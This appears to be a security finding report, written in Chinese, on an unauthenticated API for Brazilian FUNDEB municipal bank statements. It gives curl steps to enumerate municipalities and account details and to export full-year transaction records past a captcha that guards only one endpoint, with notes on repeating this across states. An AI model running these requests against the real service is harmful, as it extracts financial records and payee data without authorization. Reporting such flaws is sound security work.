# FUNDEB 市镇对账单 BFF 全族无鉴权：匿名按 cidadeId 枚举并整年导出公共账户流水

## 结论
`/api/v1/public/contas-contacorrente-extrato-fundeb-bff` 前缀下四个动作全部零鉴权，可串成一条完整导出链：

| 动作 | 作用 |
|---|---|
| `GET /estados/cidades?codigo=<UF>` | 枚举该州全部市镇 id（枚举起点） |
| `GET /cidades/{id}/contas` | 按 cidadeId 取市镇 FUNDEB 账户坐标（合作社/账号/户名/机构） |
| `GET /extratos/lancamentos?...` | 逐笔交易明细 JSON（日期/金额/借贷/对方名称/CPF-CNPJ/摘要） |
| `GET /extratos/lancamentos/export/{csv,pdf}?...` | 整年官方对账单下载 |

不需要 Authorization / Cookie / Referer / Origin。唯一挂 captcha 的是 `/extratos/cabecalho`（`X-Recaptcha-Token`，缺失回 400 `Captcha obrigatório.`），明细与导出端点均不校验 → bot 防护形同虚设。

实测规模（单市镇单账户、2024 全年）：JSON 22 条 / 3,972B；CSV 1,749,616B / 5,484 行；PDF 902,439B / 209 页（`%PDF-2.0`）。

## 前置条件
- 目标 API 网关 443 可达；**本机挂系统代理 / fake-ip 时必须 `curl --noproxy '*'`**（否则拿到代理页造成假 200，这是本类第一误报源）。
- 零账号、零 Cookie、零 Token。
- 限速 ≥5s/请求（实测 10 个连续请求全部成功，未见 429）。
- `dataAberturaConta` 是服务端必填参数，取值来自 `/cidades/{id}/contas` 返回的 `criadoEm`。

## 复现步骤

```bash
B=https://<API_GW>/api/v1/public/contas-contacorrente-extrato-fundeb-bff
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 1) 枚举市镇 id（起点）
```bash
curl -sS --noproxy '*' -A "$UA" -w '\nHTTP=%{http_code} SIZE=%{size_download}\n' \
  "$B/estados/cidades?codigo=RS" -o cidades.json
python3 -c "import json;d=json.load(open('cidades.json'));print(len(d),d[:2])"
```
判据：200 / `application/json` / 数组元素 `{"id":228,"nome":"<MUNICIPIO>"}`。实测 123 个市镇 / 4,082B。
注意：这里的 `id` 是接口自己的编号，**不是 IBGE 码**，两者混用会 404。

### 2) 由 cidadeId 取账户坐标
```bash
curl -sS --noproxy '*' -A "$UA" "$B/cidades/1/contas" -o contas.json
python3 -m json.tool contas.json
```
实测回显（脱敏）：
```json
[{"cidadeId":"1","codCooperativa":"0101","numeroConta":"65844-6",
  "nomeTitular":"GABINETE DO PREFEITO","agenciaPosto":"03","ativo":true},
 {"cidadeId":"1","codCooperativa":"0101","numeroConta":"01142-6",
  "nomeTitular":"SECRETARIA MUNICIPAL DE EDUCACAO E CULTURA","agenciaPosto":"03","ativo":true}]
```
判据：200，数组元素含 `cidadeId/codCooperativa/numeroConta/nomeTitular/agenciaPosto/ativo`（另有 `criadoEm` 作为下一步的 `dataAberturaConta`）。

### 3) 逐笔明细（JSON）
```bash
curl -sS --noproxy '*' -A "$UA" \
  "$B/extratos/lancamentos?estado=RS&cidadeId=1&codCooperativa=0101&numeroConta=65844-6&agenciaPosto=03&dataInicio=2024-01&dataFim=2024-12&page=0&size=10&dataAberturaConta=2019-05-16" \
  -o lanc.json
```
实测回显（脱敏）：
```json
{"lancamentos":{"content":[
  {"dataLancamento":"2024-01-04","nomeDestinatarioDepositante":"PREFEITURA MUNICIPAL <MUNICIPIO>",
   "cpfCnpj":"94.***.***/0001-**","historicoFinalidade":"TED","valor":60000.00,"debitoCredito":"C"},
  {"dataLancamento":"2024-01-17","nomeDestinatarioDepositante":"<REDACTED>",
   "cpfCnpj":"006.***-**","historicoFinalidade":"DEB. FOLHA PAGTO","valor":-29200.27,"debitoCredito":"D"}
 ],"totalElements":22}}
```
判据：200，`lancamentos.content[]` 有真实流水字段；金额负数表示借记，`debitoCredito` 为 C/D。

### 4) 整年导出 CSV / PDF
```bash
P="estado=RS&cidadeId=1&codCooperativa=0101&numeroConta=65844-6&agenciaPosto=03&dataInicio=2024-01&dataFim=2024-12&dataAberturaConta=2019-05-16"

curl -sS --noproxy '*' -A "$UA" -H 'Accept: text/csv' \
  "$B/extratos/lancamentos/export/csv?$P" -o ext.csv
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/pdf' \
  "$B/extratos/lancamentos/export/pdf?$P" -o ext.pdf

wc -l ext.csv
head -1 ext.csv
xxd -l 8 ext.pdf
python3 -c "import pypdf;r=pypdf.PdfReader('ext.pdf');print(len(r.pages))"
```
判据：
- CSV：200 / `text/csv`，表头
  `BANCO;AGENCIA;CONTA;NOME_TITULAR;CNPJ_TITULAR;NOME_RESPONSAVEL;CPF_RESPONSAVEL;DT_LANCAMENTO;NOME_DESTINATARIO;CPF_CNPJ;HISTORICO_FINALIDADE;VALOR;DEBITO_CREDITO`
- PDF：200 / `application/pdf`，魔数 `25504446`（`%PDF-2.0`），正文含 `Extrato de conta do FUNDEB`、账号、市镇名、CNPJ、责任人姓名与掩码 CPF、期间 `01/2024-12/2024`。

实测：CSV 1,749,616B / 5,484 行；PDF 902,439B / 209 页。

## 阴性对照与鉴权对照（必做，否则分不清「没数据」和「没鉴权」）

| 对照 | 结果 | 结论 |
|---|---|---|
| `GET /cidades/99999/contas` | 404 `{"message":"Erro ao consultar Api do Extrato Fundeb..."}` | 返回 200 的是真实账户数据 |
| 不存在账号 `numeroConta=99999-9` | 200 `{"content":[],"totalElements":0}` | 空集合，不是统一兜底页 |
| 同一请求带 943B 0-role WSO2 token vs 不带 | 均 200，body 逐字节同长（2,248B/2,248B） | 不是 token 校验被绕过 |
| 不带 Origin / Referer / Cookie | 仍 200 | 无 CORS/来源门 |
| `GET /extratos/cabecalho`（同族） | 400 `Captcha obrigatório.` | captcha 只加在 cabecalho，明细/导出旁路 |

## 常见失败原因
| 现象 | 判断 |
|---|---|
| 404 `Erro ao consultar Api do Extrato Fundeb` | cidadeId 用错（用了 IBGE 码或不存在 id） |
| 400 / 参数错误 | 漏 `dataAberturaConta`；或 codCooperativa/agenciaPosto 与账户不匹配 |
| 200 但 `content: []` | 该账户该时间段确实无流水，换账户或换月份 |
| 429 | 请求间隔拉到 ≥5s |
| 拿到 HTML/代理页 | 没加 `--noproxy '*'`（requests 用 `trust_env=False`） |
| 导出返回 JSON 错误 | 缺 `Accept` 头（导出路由靠 Accept 分流） |

## 横向扩展
同一前缀 + 同一套参数换 `codigo=<其他 UF>` 即可重复枚举；123 个市镇/州 × 4 个动作构成可批量化面，但**只取最小样本作证**，不要全量拉生产数据。

## 边界与定级
- 数据主体是市政府/教育局的公共 FUNDEB 教育经费账户，属公开财政数据面，不是个人 KYC 库。
- 真实危害点是：无鉴权 + 无限流 + 明细/导出绕过 captcha → 可按 cidadeId 批量导出含个人收款人姓名与掩码 CPF 的整年流水。
- 按「公开财政数据无鉴权批量导出面」定级（本例 medium）；对外话术不要升级为「个人金融数据泄露」。
- 全程只读 GET，不写不删；入库/外发前把收款人姓名替换 `<REDACTED>`、CPF/CNPJ 掩码化。

## 关联
- 同网关另一类缺陷（与本题无关、勿混）：`kong-jwt-plugin-iss-claim-type-unchecked-500`（Kong jwt 插件 iss 类型未校验导致 500）。